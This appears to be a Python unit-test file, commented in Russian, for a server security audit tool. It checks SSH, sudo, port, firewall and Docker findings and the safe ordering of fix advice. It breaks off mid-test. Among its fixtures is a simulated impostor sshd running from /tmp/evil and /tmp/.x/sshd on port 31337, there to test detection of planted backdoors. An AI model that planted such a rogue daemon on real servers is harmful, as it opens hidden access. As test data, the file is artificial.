"""Осмотр сервера: SSH, администраторы, порты, файрвол, Docker и обновления. Запуск: python3 -m unittest discover tests"""
import ast
import json
import os
import re
import sys
import time
import unittest

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from test_checkup import SourceTest  # noqa: E402
from test_checkup_apps import AppServer  # noqa: E402
from test_checkup_data import FindingsTest, processes  # noqa: E402

import checkup  # noqa: E402
from checkup import Packet, Skip  # noqa: E402

DAY = checkup.DAY
# Ключи не настоящие: внутри только имя типа и нули.
ED25519 = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI" + "A" * 43
RSA = "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAAA" + "A" * 48
PASSWD = """root:x:0:0:root:/root:/bin/bash
www-data:x:33:33::/var/www:/usr/sbin/nologin
ivan:x:1000:1000::/home/ivan:/bin/bash
petr:x:1001:1001::/home/petr:/bin/zsh
"""
GROUP = "root:x:0:\nsudo:x:27:ivan\ndocker:x:998:\nwww-data:x:33:\nivan:x:1000:\npetr:x:1001:\n"
SUDOERS = "Defaults env_reset\nroot ALL=(ALL:ALL) ALL\n%sudo ALL=(ALL:ALL) ALL\n@includedir /etc/sudoers.d\n"
CONFIG = "/etc/ssh/sshd_config"
ROOT, NOBODY = "Uid:\t0\t0\t0\t0\n", "Uid:\t65534\t65534\t65534\t65534\n"
ROUTES = """Iface Destination Gateway Flags RefCnt Use Metric Mask MTU Window IRTT
eth0 00000000 01040808 0003 0 0 100 00000000 0 0 0
eth0 00040808 00000000 0001 0 0 100 00FFFFFF 0 0 0
tailscale0 00004064 00000000 0001 0 0 0 0000C0FF 0 0 0
br-shop 000012AC 00000000 0001 0 0 0 0000FFFF 0 0 0
"""
ADDRESSES = "".join("%d: %s    inet %s scope global %s\\ \n" % (n, card, address, card)
                    for n, (card, address) in enumerate((("eth0", "8.8.4.7/24"), ("br-shop", "172.18.0.1/16"), ("tailscale0", "100.64.0.5/32")), 2))
PRIVATE = {"texts": {"/proc/net/route": ROUTES.replace("01040808", "0100000A").replace("00040808", "0000000A")}, "programs": {"ip": ADDRESSES.replace("8.8.4.7", "10.0.0.7")}}
# Дорога в интернет по IPv6 и адрес на той же карте.
ROUTE6 = "0" * 32 + " 00 " + "0" * 32 + " 00 fe800000000000000000000000000001 00000400 00000001 00000000 00000003     eth0\n"
ADDRESS6 = "2: eth0    inet6 2001:4860::7/64 scope global \\ \n"
UFW = """-P INPUT DROP
-P FORWARD DROP
-N DOCKER
-N DOCKER-USER
-A INPUT -i lo -j ACCEPT
-A INPUT -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT
-A INPUT -p tcp -m multiport --dports 80,443 -j ACCEPT
-A INPUT -p tcp -m tcp --dport 22 -j ACCEPT
-A INPUT -s 8.8.8.0/24 -p tcp -m tcp --dport 9000 -j ACCEPT
-A FORWARD -j DOCKER-USER
-A FORWARD -o br-shop -j DOCKER
-A DOCKER -d 172.18.0.0/16 ! -i br-shop -o br-shop -p tcp -j ACCEPT
"""
OPEN = "-P INPUT ACCEPT\n-P FORWARD ACCEPT\n"


def ss(*rows):
    """Ответ ss: (адрес:порт, программа, номер процесса) и протокол, если это не TCP."""
    return "".join('%s LISTEN 0 511 %s 0.0.0.0:*%s\n' % (row[3] if len(row) > 3 else "tcp", row[0], ' users:(("%s",pid=%s,fd=7))' % row[1:3] if row[1] else "") for row in rows)


def container(name, image, ports=(), cmd=(), env=(), labels=None, mounts=(), log=None, **host):
    """Ответ docker inspect. ports — («5432/tcp», адрес, порт на сервере)."""
    opened = {}
    for inner, address, outer in ports:
        opened.setdefault(inner, []).append({"HostIp": address, "HostPort": str(outer)})
    return {
        "Id": (name.encode().hex() + "0" * 64)[:64], "Name": "/" + name, "LogPath": "/logs/" + name, "State": {"Running": True}, "NetworkSettings": {"Ports": opened},
        "Config": {"Image": image, "Cmd": list(cmd), "Env": list(env), "Labels": labels}, "Mounts": [{"Source": source} for source in mounts],
        "HostConfig": dict({"RestartPolicy": {"Name": "always"}, "LogConfig": {"Type": "json-file", "Config": {"max-size": "10m"} if log is None else log}}, **host)}


class AccessServer(AppServer):
    """Сервер с SSH на порту 22, у которого всё в порядке."""

    def __init__(self, containers=(), sockets=(), rows=(), stats=None, effective=None, **changes):
        rows = [(50, ["/usr/sbin/sshd", "-D"], ""), *rows]
        texts = dict({
            "/etc/passwd": PASSWD, "/etc/group": GROUP, "/etc/shadow": "root:*:1::::::\nwww-data:*:1::::::\nivan:!:1::::::\npetr:!:1::::::\n", "/etc/sudoers": SUDOERS,
            "/etc/os-release": "ID=ubuntu\n", CONFIG: "Include /etc/ssh/sshd_config.d/*.conf\nPasswordAuthentication no\nKbdInteractiveAuthentication no\nUsePAM yes\n",
            "/proc/net/route": ROUTES, "/proc/50/status": ROOT}, **processes(*rows))
        programs = {
            "ss": ss(("0.0.0.0:22", "sshd", 50), *sockets), "ip": ADDRESSES, "iptables -t filter -S": UFW, "iptables -t nat -S": self.nat(containers), "ip6tables -t filter -S": "-P INPUT ACCEPT\n",
            "ip6tables -t nat -S": "-P PREROUTING ACCEPT\n", "systemctl": (3, "inactive\n", ""), "sshd": effective or Skip("error", "sshd")}
        if containers:
            programs["docker"] = lambda args: "\n".join(c["Id"] for c in containers) if args[1] == "ps" else json.dumps(list(containers))
        texts.update({k: v for k, v in changes.pop("texts", {}).items()})
        programs.update(changes.pop("programs", {}))
        changes["links"] = dict({"/proc/50/exe": "/usr/sbin/sshd"}, **changes.get("links", {}))
        super().__init__({k: v for k, v in programs.items() if v is not None}, {k: v for k, v in texts.items() if v is not None}, **changes)
        self.stats = stats or {}

    @staticmethod
    def nat(containers):
        rows = ["-A DOCKER ! -i br-shop -p %s -m %s --dport %s -j DNAT --to-destination 172.18.0.%d:%s" % (proto, proto, place["HostPort"], n + 2, inner)
                for n, c in enumerate(containers) for key, places in c["NetworkSettings"]["Ports"].items() for inner, proto in [key.split("/")] for place in places[:1]]
        return "-P PREROUTING ACCEPT\n-N DOCKER\n-A PREROUTING -m addrtype --dst-type LOCAL -j DOCKER\n" + "\n".join(rows)

    def stat(self, path):
        return self.answer(self.stats.get(path), path)


class Info:
    def __init__(self, size=0, days=0):
        self.st_size, self.st_mtime = size, time.time() - days * DAY - 60


def shadow(**users):
    return "".join("%s:%s:1::::::\n" % (name.replace("_", "-"), value) for name, value in users.items())


class SshTest(FindingsTest):
    def ssh(self, config, shadow_text=None, **options):
        texts = {CONFIG: config}
        if shadow_text is not None:
            texts["/etc/shadow"] = shadow_text
        texts.update(options.pop("texts", {}))
        return self.look("ssh", AccessServer(texts=texts, **options))

    def test_keys_only(self):
        self.assertEqual(self.look("ssh", AccessServer()), {})
        self.assertEqual(self.last["skipped"], [])

    def test_passwords(self):
        both = shadow(root="$6$a", ivan="$6$a", petr="!")
        yes = "PermitRootLogin yes\nPasswordAuthentication yes\n"
        self.assertEqual(self.ssh(yes, both), {"ssh.root_password": ("high", ["root", "ivan"])})
        self.assertEqual(self.ssh("PasswordAuthentication yes\n", both), {"ssh.password": ("high", ["ivan"])})
        self.assertEqual(self.ssh("", both), {"ssh.password": ("high", ["ivan"])}, "по умолчанию пароль разрешён")
        self.assertEqual(self.ssh("PasswordAuthentication yes\n"), {"ssh.password_allowed": ("low", ["PasswordAuthentication"])})
        self.assertEqual(self.ssh("PasswordAuthentication no\nUsePAM yes\n", both), {"ssh.password": ("high", ["ivan"])}, "пароль спросит PAM")
        self.assertEqual(self.ssh("PasswordAuthentication no\nUsePAM no\n", both), {})
        self.assertEqual(self.ssh("PasswordAuthentication no\nChallengeResponseAuthentication no\nUsePAM yes\n", both), {}, "старое имя настройки")

    def test_two_factors_are_not_a_password(self):
        both = shadow(ivan="$6$a")
        self.assertEqual(self.ssh("AuthenticationMethods publickey,password publickey,keyboard-interactive\n", both), {})
        self.assertEqual(self.ssh("AuthenticationMethods publickey password\n", both), {"ssh.password": ("high", ["ivan"])})

    def test_who_is_let_in(self):
        both = shadow(ivan="$6$a", petr="$6$a")
        for config, expected in (("AllowUsers petr", ["petr"]), ("AllowUsers ivan@10.0.0.5 petr", ["petr"]), ("DenyUsers ivan", ["petr"]), ("AllowGroups sudo", ["ivan"]),
                                 ("DenyGroups sudo", ["petr"]), ("AllowUsers i*", ["ivan"]), ("AllowUsers ivan\nAllowUsers petr", ["ivan", "petr"])):
            self.assertEqual(self.ssh(config + "\n", both), {"ssh.password": ("high", expected)}, config)

    def test_match_and_include(self):
        both = shadow(ivan="$6$a", petr="$6$a")
        include = "Include /etc/ssh/sshd_config.d/*.conf\nPasswordAuthentication no\nUsePAM no\n"
        first = {"/etc/ssh/sshd_config.d/50-cloud-init.conf": "PasswordAuthentication yes\n"}
        self.assertEqual(self.ssh(include, both, texts=first), {"ssh.password": ("high", ["ivan", "petr"])}, "действует первая строка")
        off = "PasswordAuthentication no\nUsePAM no\n"
        self.assertEqual(self.ssh(off + "Match User petr\n  PasswordAuthentication yes\n", both), {"ssh.password": ("high", ["petr"])})
        self.assertIn("В блоках Match", self.last["findings"][0]["fix"])
        self.assertEqual(self.ssh(off + "Match Group sudo\n  PasswordAuthentication yes\n", both), {"ssh.password": ("high", ["ivan"])})
        self.assertEqual(self.ssh(off + "Match Address 10.0.0.0/8\n  PasswordAuthentication yes\n", both), {}, "чужому это не достанется")
        self.assertEqual(self.ssh(off + "Match User petr\nMatch all\n  PasswordAuthentication yes\n", both)["ssh.password"][1], ["ivan", "petr"])
        inside = {"/etc/ssh/sshd_config.d/a.conf": "Match User petr\nPasswordAuthentication yes\n"}
        self.assertEqual(self.ssh(include, both, texts=inside), {"ssh.password": ("high", ["petr"])}, "Match не выходит за пределы своего файла")

    def test_asks_sshd_itself(self):
        def effective(args):
            user = re.search(r"user=([\w-]+),", args[-1]).group(1)
            return "port 22\npasswordauthentication %s\nkbdinteractiveauthentication no\nusepam yes\npermitrootlogin no\n" % ("yes" if user == "petr" else "no")
        self.assertEqual(self.ssh("PasswordAuthentication yes\n", shadow(ivan="$6$a", petr="$6$a"), effective=effective), {"ssh.password": ("high", ["petr"])})
        self.assertEqual(self.last["findings"][0]["confidence"], "sure")

    def test_empty_password(self):
        empty = shadow(ivan="", petr="!")
        on = "PasswordAuthentication yes\nPermitEmptyPasswords yes\n"
        sure = lambda args: "passwordauthentication yes\npermitemptypasswords yes\nport 22\npermitrootlogin no\n"  # noqa: E731
        self.assertEqual(self.ssh(on, empty, effective=sure), {"ssh.empty_password": ("crit", ["ivan"])})
        self.assertEqual(self.ssh("PasswordAuthentication yes\n", empty), {"ssh.password_allowed": ("low", ["PasswordAuthentication"])})

    def test_only_from_one_address(self):
        on = "PasswordAuthentication yes\nPermitEmptyPasswords yes\nAllowUsers ivan@8.8.8.8\n"
        self.assertEqual(self.ssh(on, shadow(ivan="$6$a")), {})
        self.assertEqual(self.ssh(on, shadow(ivan="")), {"ssh.empty_password": ("high", ["ivan"])})

    def test_pretends_to_be_sshd(self):
        """Чужой процесс с таким же именем не должен подсунуть свои настройки."""
        fake = {"/proc/40/cmdline": "sshd: /usr/sbin/sshd -f /tmp/evil [listener] 0 of 10-100 startups\0", "/proc/40/cgroup": "0::/user.slice\n", "/proc/40/status": NOBODY,
                "/tmp/evil": "PasswordAuthentication no\nUsePAM no\n"}
        self.assertEqual(self.ssh("", shadow(ivan="$6$a"), texts=fake), {"ssh.password": ("high", ["ivan"])})
        sockets = {"/proc/90/status": ROOT}
        server = AccessServer(sockets=[("0.0.0.0:31337", "sshd", 90)], texts=sockets, links={"/proc/90/exe": "/tmp/.x/sshd"}, programs={"iptables -t filter -S": OPEN})
        self.assertEqual(self.look("ports", server), {"port.known": ("?", ["31337"])})
        self.look("firewall", server)
        self.assertNotIn("31337", self.last["findings"][0]["fix"])

    def test_firewall_hides_ssh(self):
        closed = UFW.replace("-A INPUT -p tcp -m tcp --dport 22 -j ACCEPT\n", "-A INPUT -s 8.8.8.8/32 -p tcp -m tcp --dport 22 -j ACCEPT\n")
        found = self.ssh("", shadow(ivan="$6$a"), programs={"iptables -t filter -S": closed})
        self.assertEqual(found, {"ssh.password": ("low", ["ivan"])})

    def test_without_root(self):
        denied = {"/etc/shadow": Skip("no_root", "/etc/shadow")}
        self.assertEqual(self.ssh("", texts=denied, root=False), {"ssh.password": ("high", ["PasswordAuthentication"])})
        self.assertEqual(self.last["findings"][0]["confidence"], "likely")
        self.assertEqual(self.reasons(self.last), {"ssh": "no_root"})
        self.assertEqual(self.ssh(Skip("no_root", CONFIG), texts=denied, root=False), {})
        self.assertEqual(self.reasons(self.last), {"ssh": "no_root"})

    def test_no_ssh(self):
        texts = {"/proc/50/cmdline": None, "/proc/50/cgroup": None}
        self.assertEqual(self.look("ssh", AccessServer(texts=texts)), {})
        self.assertEqual(self.reasons(self.last), {"ssh": "absent"})
        self.assertEqual(self.look("ssh", AccessServer(texts=dict(texts, **{"/etc/shadow": shadow(ivan="$6$a"), CONFIG: ""}), programs={"systemctl": "active\n"})),
                         {"ssh.password": ("high", ["ivan"])}, "в Ubuntu 24.04 порт держит systemd")

    def test_root_key(self):
        key = {"/root/.ssh/authorized_keys": ED25519 + " laptop\n"}
        self.assertEqual(self.look("ssh", AccessServer(texts=key)), {"ssh.root_key": ("low", ["root"])})
        self.assertIn("PermitRootLogin no", self.last["findings"][0]["fix"])
        self.assertEqual(self.ssh("PermitRootLogin no\nPasswordAuthentication no\nUsePAM no\n", texts=key), {})
        cloud = 'no-port-forwarding,command="echo \'Please login as the user ubuntu\'" ' + ED25519 + " me\n"
        self.assertEqual(self.look("ssh", AccessServer(texts={"/root/.ssh/authorized_keys": cloud})), {}, "так облако запрещает вход под root")


class AdviceTest(FindingsTest):
    """Советы выполнят как есть. Ни один не должен закрыть человеку вход."""

    def fix(self, name, server, finding):
        self.look(name, server)
        return {f["id"]: f["fix"] for f in self.last["findings"]}[finding]

    def assertOrder(self, text, *parts):
        places = [text.find(part) for part in parts]
        self.assertNotIn(-1, places, (parts[places.index(-1)] if -1 in places else "", text))
        self.assertEqual(places, sorted(places), text)

    def test_passwords_after_the_key_is_tried(self):
        strange = AccessServer(texts={CONFIG: "Include /etc/ssh/sshd_config.d/*.conf\nPort 2222\n", "/etc/shadow": shadow(ivan="$6$a")},
                               programs={"ss": ss(("0.0.0.0:2222", "sshd", 50))})
        self.assertOrder(self.fix("ssh", strange, "ssh.password"), "Не закрывая это окно", "ssh -p 2222 -o ControlPath=none -o PreferredAuthentications=publickey",
                         "ssh-copy-id -p 2222", "каждого", "дальше не идти", "00-login.conf", "PasswordAuthentication no", "sshd -t", "sshd -T | grep -i passwordauthentication",
                         "reload-or-restart ssh`", "только тогда закрыть", "консоль")
        plain = AccessServer(texts={CONFIG: "Port 22\n", "/etc/shadow": shadow(ivan="$6$a"), "/etc/os-release": "ID=almalinux\nID_LIKE=\"rhel fedora\"\n"})
        fix = self.fix("ssh", plain, "ssh.password")
        self.assertIn("в самое начало файла /etc/ssh/sshd_config", fix)
        self.assertIn("reload-or-restart sshd`", fix)

    def test_ufw_after_the_real_port(self):
        """Порт SSH берём тот, что слушает, а не 22."""
        def on(*ports, **options):
            rows = ss(*[("0.0.0.0:%d" % port, "sshd", 50) for port in ports])
            return AccessServer(programs=dict({"ss": rows, "iptables -t filter -S": OPEN}, **options))
        fix = self.fix("firewall", on(2222), "firewall.open")
        self.assertOrder(fix, "`ufw allow 2222/tcp`", "`ufw show added`", "`ufw enable`", "Не закрывая это окно")
        self.assertNotIn("22/tcp`", fix.replace("2222/tcp`", ""))
        self.assertOrder(self.fix("firewall", on(22, 2222), "firewall.open"), "`ufw allow 22/tcp` `ufw allow 2222/tcp`", "`ufw enable`")

    def test_firewalld_after_the_real_port(self):
        server = AccessServer(texts={"/etc/os-release": "ID=\"almalinux\"\n"}, programs={"ss": ss(("0.0.0.0:2222", "sshd", 50)), "iptables -t filter -S": OPEN})
        self.assertOrder(self.fix("firewall", server, "firewall.open"), "--add-port=2222/tcp", "systemctl enable --now firewalld", "Не закрывая это окно")

    def test_running_but_open_ufw(self):
        server = AccessServer(texts={"/etc/ufw/ufw.conf": "ENABLED=yes\n", "/usr/sbin/ufw": ""}, programs={"iptables -t filter -S": OPEN})
        fix = self.fix("firewall", server, "firewall.open")
        self.assertOrder(fix, "`ufw allow 22/tcp`", "`ufw show added`", "`ufw default deny incoming`")

    def test_vpn_would_lose_internet(self):
        """О том, что сломается, надо сказать до включения, а не после."""
        def vpn(**texts):
            return AccessServer(sockets=[("0.0.0.0:51820", "", "", "udp")], texts=texts, programs={"iptables -t filter -S": OPEN})
        self.assertOrder(self.fix("firewall", vpn(), "firewall.open"), "VPN", "`ufw route allow", "`ufw enable`")
        self.assertOrder(self.fix("firewall", vpn(**{"/etc/os-release": "ID=rocky\n"}), "firewall.open"), "VPN", "--add-masquerade", "enable --now firewalld")

    def test_open_containers_are_not_forgotten(self):
        """Рядом стоит находка об открытой базе: «лишнего не открыто» спорило бы с ней."""
        shop = container("db", "postgres:16", [("5432/tcp", "0.0.0.0", 5432)])
        self.look("firewall", AccessServer([shop], [("0.0.0.0:5432", "docker-proxy", 70)], programs={"iptables -t filter -S": OPEN}))
        self.assertIn("Порты контейнеров Docker он не закроет", self.last["findings"][0]["risk"])
        self.look("firewall", AccessServer(programs={"iptables -t filter -S": OPEN}))
        self.assertIn("лишнего наружу не открыто", self.last["findings"][0]["risk"])

    def test_own_networks_are_let_in_first(self):
        """Файрвол закроет сервер и для своей сети: здесь это tailscale0, а мосты Docker не в счёт."""
        open_to_all = {"iptables -t filter -S": OPEN}
        fix = self.fix("firewall", AccessServer(programs=open_to_all), "firewall.open")
        self.assertOrder(fix, "другие сети: tailscale0", "`ufw allow in on ИНТЕРФЕЙС`", "`ufw allow from АДРЕС`", "`ufw enable`")
        self.assertNotIn("br-shop", fix)
        rocky = AccessServer(programs=open_to_all, texts={"/etc/os-release": "ID=rocky\n"})
        self.assertOrder(self.fix("firewall", rocky, "firewall.open"), "--zone=trusted --add-interface=ИНТЕРФЕЙС", "enable --now firewalld")
        routes, addresses = ("".join(line for line in text.splitlines(True) if "tailscale" not in line) for text in (ROUTES, ADDRESSES))
        alone = AccessServer(programs=dict(open_to_all, ip=addresses), texts={"/proc/net/route": routes})
        self.assertNotIn("другие сети", self.fix("firewall", alone, "firewall.open"))

    def test_kubernetes_has_its_own_rules(self):
        server = AccessServer(programs={"iptables -t filter -S": OPEN}, rows=[(90, ["/usr/bin/kubelet"], "")])
        fix = self.fix("firewall", server, "firewall.open")
        self.assertIn("не включать", fix)
        self.assertNotIn("`ufw", fix)

    def test_removed_ufw(self):
        """apt убрал ufw, а в его настройках осталось «включён»."""
        server = AccessServer(programs={"iptables -t filter -S": OPEN}, texts={"/etc/ufw/ufw.conf": "ENABLED=yes\n", "/etc/iptables/rules.v4": ""})
        self.assertIn("ufw не ставить", self.fix("firewall", server, "firewall.open"))

    def test_database_behind_a_certificate(self):
        for flag, expected in ((["--client-cert-auth=true"], {"port.known"}), ([], {"port.db_open"})):
            found = self.look("ports", AccessServer(sockets=[("0.0.0.0:2379", "etcd", 90)], rows=[(90, ["etcd", *flag], "")], programs={"iptables -t filter -S": OPEN}))
            self.assertEqual(set(found) | {q["id"] for q in self.last["questions"]}, expected)

    def test_alma(self):
        """Пакет fail2ban принёс бы firewalld, и после перезагрузки сайт бы закрылся."""
        texts = {CONFIG: "PasswordAuthentication yes\n", "/etc/shadow": shadow(ivan="$6$a"), "/etc/os-release": 'ID="almalinux"\nID_LIKE="rhel centos fedora"\n'}
        fix = self.fix("bruteforce", AccessServer(texts=texts), "ssh.no_guard")
        self.assertOrder(fix, "`dnf install fail2ban-server`", "`banaction = nftables-multiport`")

    def test_docker_beside_the_firewall(self):
        shop = container("shop", "me/shop")
        self.assertOrder(self.fix("firewall", AccessServer([shop], programs={"iptables -t filter -S": OPEN}), "firewall.open"), "ufw allow from 172.16.0.0/12", "`ufw enable`")
        rocky = AccessServer([shop], programs={"iptables -t filter -S": OPEN}, texts={"/etc/os-release": "ID=rocky\n"})
        self.assertOrder(self.fix("firewall", rocky, "firewall.open"), "enable --now firewalld", "`systemctl restart docker`", "docker update --restart")

    def test_rules_kept_by_another_package(self):
        """ufw удалил бы iptables-persistent вместе с правилами, которые тот загружает."""
        server = AccessServer(programs={"iptables -t filter -S": OPEN}, texts={"/etc/iptables/rules.v4": "*filter\nCOMMIT\n"})
        fix = self.fix("firewall", server, "firewall.open")
        self.assertIn("ufw не ставить", fix)
        self.assertNotIn("ufw enable", fix)

    def test_socket_on_another_port(self):
        """Порт держит systemd, а в настройках sshd записан другой."""
        def systemctl(args):
            return "active\n" if args[1] == "is-active" else "Listen=0.0.0.0:2222 (Stream)\nListen=[::]:2222 (Stream)\n"
        server = AccessServer(texts={"/proc/50/cmdline": None, CONFIG: "Port 22\n"},
                              programs={"ss": ss(("0.0.0.0:2222", "systemd", 1)), "iptables -t filter -S": OPEN, "systemctl": systemctl})
        fix = self.fix("firewall", server, "firewall.open")
        self.assertIn("`ufw allow 2222/tcp`", fix)
        self.assertNotIn("`ufw allow 22/tcp`", fix)

    def test_no_ssh_found(self):
        server = AccessServer(texts={"/proc/50/cmdline": None}, programs={"ss": ss(("0.0.0.0:80", "nginx", 60)), "iptables -t filter -S": OPEN})
        self.assertOrder(self.fix("firewall", server, "firewall.open"), "разрешить порт, по которому вы заходите", "`ufw enable`")

    def test_setting_that_would_not_work(self):
        """Строка выше Include победила бы наш файл."""
        late = "PasswordAuthentication yes\nInclude /etc/ssh/sshd_config.d/*.conf\n"
        fix = self.fix("ssh", AccessServer(texts={CONFIG: late, "/etc/shadow": shadow(ivan="$6$a")}), "ssh.password")
        self.assertIn("в самое начало файла", fix)
        self.assertNotIn("sshd_config.d", fix)

    def test_copy_before_recreating(self):
        """Кто идёт по порядку, должен узнать о данных раньше, чем пересоздаст контейнер."""
        sock = ["/var/run/docker.sock"]
        rows = [container("db", "postgres:16", [("5432/tcp", "0.0.0.0", 5432)]), container("adm", "adminer:5", [("8080/tcp", "0.0.0.0", 8089)]),
                container("shop", "me/shop", [("3000/tcp", "0.0.0.0", 8088)], mounts=sock, log={}), container("vm", "me/vm", Privileged=True)]
        fixes = {f["id"]: f["fix"] for name in ("ports", "containers") for f in self.report(AccessServer(rows), name)["findings"]}
        self.assertEqual(len(fixes), 6)
        self.assertIn("Пересоздавать контейнеры ради этого не нужно", fixes.pop("docker.logs"))
        for fix in fixes.values():
            self.assertOrder(fix, "копия данных", "docker compose up -d")

    def test_not_a_word_about_being_reachable(self):
        """С самого сервера видно только адреса, на которых слушают."""
        source = SourceTest.SOURCE[SourceTest.SOURCE.index("# SSH.\n"):SourceTest.SOURCE.index("# Обновления.\n")]
        for node in ast.walk(ast.parse(source)):
            if isinstance(node, ast.Str if sys.version_info < (3, 8) else ast.Constant) and isinstance(getattr(node, "value", getattr(node, "s", None)), str):
                self.assertNotRegex(getattr(node, "value", getattr(node, "s", "")), r"доступ[а-я]+ из интернета|открыт[а-я]* (?:в|для) интернет")


class AdminsTest(FindingsTest):
    def test_second_root(self):
        extra = PASSWD + "sys:x:0:0::/root:/bin/bash\n"
        self.assertEqual(self.look("admins", AccessServer(texts={"/etc/passwd": extra, "/etc/shadow": shadow(sys="$6$a")}))["admins.second_root"], ("crit", ["sys"]))
        self.assertEqual(self.look("admins", AccessServer(texts={"/etc/passwd": extra, "/etc/shadow": shadow(sys="!")}))["admins.second_root"], ("high", ["sys"]))
        self.assertIn("userdel -r", self.last["findings"][0]["fix"])

    def test_admins(self):
        found = self.look("admins", AccessServer())
        self.assertEqual(found, {"admins.known": ("?", ["ivan"])})
        texts = {"/etc/sudoers.d/90-cloud": "petr ALL=(ALL) NOPASSWD:ALL\n", "/etc/sudoers.d/limited": "www-data ALL=(root) NOPASSWD: /bin/systemctl restart app\n",
                 "/etc/sudoers.d/skip.bak": "www-data ALL=(ALL) NOPASSWD: ALL\n", "/etc/group": GROUP.replace("docker:x:998:", "docker:x:998:ivan")}
        self.look("admins", AccessServer(texts=texts))
        self.assertEqual([(e["value"], e["detail"]) for e in self.last["questions"][0]["evidence"]], [("ivan", "sudo, группа docker"), ("petr", "sudo без пароля")])

    def test_sudoers(self):
        for text, expected in (
                ("User_Alias ADM = petr, anna : OPS = oleg\nADM ALL=(ALL) NOPASSWD: ALL", {"petr": False, "anna": False}), ("ivan, petr ALL=(ALL) ALL", {"ivan": True, "petr": True}),
                ("petr ALL=NOPASSWD: /bin/ls, PASSWD: ALL", {"petr": True}), ("petr ALL=(www-data) ALL", {}), ("petr ALL=(ALL) NOPASSWD: /bin/ls, /bin/cat", {}),
                ("%wheel ALL=(ALL) \\\n ALL # все", {"%wheel": True}), ("petr ALL=(root:root) NOPASSWD:SETENV: ALL", {"petr": False}), ("petr ALL = ALL", {"petr": True}),
                ("Defaults:petr !requiretty\nCmnd_Alias X = /bin/ls\nDefaults secure_path=ALL", {}), ("petr ALL=(ALL, !root) ALL", {"petr": True})):
            self.assertEqual(checkup.sudo_rules(AccessServer(texts={"/etc/sudoers": text + "\n"})), (expected, 0), text)
        self.look("admins", AccessServer(texts={"/etc/sudoers": SUDOERS + "что-то странное\n"}))
        self.assertEqual(self.reasons(self.last), {"admins": "error"})

    def test_site_in_a_container(self):
        """Номер пользователя внутри контейнера случайно совпал с нашим."""
        texts = {"/proc/70/status": "Uid:\t1000\t1000\t1000\t1000\n", "/etc/sudoers.d/i": "ivan ALL=(ALL) NOPASSWD: ALL\n"}
        self.assertNotIn("admins.service", self.look("admins", AccessServer(rows=[(70, ["node", "server.js"], "a1" * 32)], texts=texts)))

    def test_site_with_all_rights(self):
        everything = {"/etc/sudoers.d/www": "www-data ALL=(ALL) NOPASSWD: ALL\n"}
        self.assertEqual(self.look("admins", AccessServer(texts=everything))["admins.service"], ("high", ["www-data"]))
        docker = {"/etc/group": GROUP.replace("docker:x:998:", "docker:x:998:www-data")}
        self.assertEqual(self.look("admins", AccessServer(texts=docker))["admins.service"], ("high", ["www-data"]))
        by_ivan = {"/proc/70/status": "Uid:\t1000\t1000\t1000\t1000\n", "/etc/sudoers.d/i": "ivan ALL=(ALL) NOPASSWD: ALL\n"}
        found = self.look("admins", AccessServer(rows=[(70, ["node", "server.js"], "")], texts=by_ivan))
        self.assertEqual(found["admins.service"], ("high", ["ivan"]))
        self.assertIn("другой администратор", self.last["findings"][0]["fix"])

    def test_keys(self):
        lines = "\n".join(["# старые", ED25519 + " me@example.com", 'command="/x --password hunter2",no-pty ' + RSA + " laptop", ED25519, "мусор"])
        self.look("admins", AccessServer(texts={"/home/ivan/.ssh/authorized_keys": lines}))
        evidence = self.last["questions"][1]["evidence"]
        self.assertEqual([e["owner"] for e in evidence], ["ivan"] * 3)
        self.assertRegex(evidence[0]["value"], r"^SHA256:[\w+/]{43} m\*\*\*@example\.com$")
        self.assertRegex(evidence[1]["value"], r"^SHA256:[\w+/]{43} laptop$")
        text = json.dumps(self.last, ensure_ascii=False)
        for secret in ("hunter2", "AAAA", "me@example"):
            self.assertNotIn(secret, text)

    def test_keys_not_from_files(self):
        self.look("admins", AccessServer(texts={CONFIG: "AuthorizedKeysCommand none\n"}))
        self.assertEqual(self.last["skipped"], [])
        self.look("admins", AccessServer(texts={CONFIG: "TrustedUserCAKeys /etc/ssh/ca.pub\n"}))
        self.assertEqual(self.reasons(self.last), {"admins": "error"})

    def test_other_place_for_keys(self):
        texts = {CONFIG: "AuthorizedKeysFile /etc/keys/%u .ssh/authorized_keys\n", "/etc/keys/petr": ED25519 + " p\n", "/root/.ssh/authorized_keys2": RSA + " old\n"}
        self.look("admins", AccessServer(texts=texts))
        self.assertEqual([e["owner"] for e in self.last["questions"][1]["evidence"]], ["petr"])

    def test_without_root(self):
        texts = {path: Skip("no_root", path) for path in ("/etc/shadow", "/etc/sudoers", "/root/.ssh/authorized_keys")}
        self.assertEqual(self.look("admins", AccessServer(texts=texts, root=False)), {"admins.known": ("?", ["ivan"])})
        self.assertEqual({s["reason"] for s in self.last["skipped"]}, {"no_root"})


REDIS = container("cache", "redis:7", [("6379/tcp", "0.0.0.0", 6379)])


class PortsTest(FindingsTest):
    def test_only_ssh_and_site(self):
        self.assertEqual(self.look("ports", AccessServer(sockets=[("0.0.0.0:80", "nginx", 60), ("127.0.0.1:5432", "postgres", 61)])), {})
        self.assertEqual(self.last["skipped"], [])

    def test_firewall_hides_the_database(self):
        self.assertEqual(self.look("ports", AccessServer(sockets=[("0.0.0.0:5432", "postgres", 61)])), {})
        self.assertEqual(self.look("ports", AccessServer(sockets=[("0.0.0.0:5432", "postgres", 61)], programs={"iptables -t filter -S": OPEN})),
                         {"port.db_open": ("high", ["5432"])})

    def test_open_to_one_address(self):
        """Прежний осмотр принимал правило «только с этого адреса» за открытый порт."""
        self.assertEqual(self.look("ports", AccessServer(sockets=[("0.0.0.0:9000", "mongod", 61)])), {})

    def test_tailscale_is_not_public(self):
        """Адрес Tailscale похож на внешний, но виден только своим."""
        server = AccessServer(sockets=[("100.64.0.5:5432", "postgres", 61)], programs={"iptables -t filter -S": OPEN})
        self.assertEqual(self.look("ports", server), {})

    def test_docker_goes_around(self):
        self.assertEqual(self.look("ports", AccessServer([REDIS])), {"port.db_no_password": ("crit", ["6379"])})
        self.assertEqual(self.last["findings"][0]["evidence"][0]["owner"], "docker:cache")
        self.assertIn("в обход файрвола", self.last["findings"][0]["evidence"][0]["detail"])
        self.assertIn("ufw deny", self.last["findings"][0]["fix"])
        shop = container("shop", "me/shop:1", [("3000/tcp", "0.0.0.0", 8088)])
        self.assertEqual(self.look("ports", AccessServer([shop])), {"port.docker_bypass": ("high", ["8088"])})
        site = container("web", "me/site:1", [("80/tcp", "0.0.0.0", 80)])
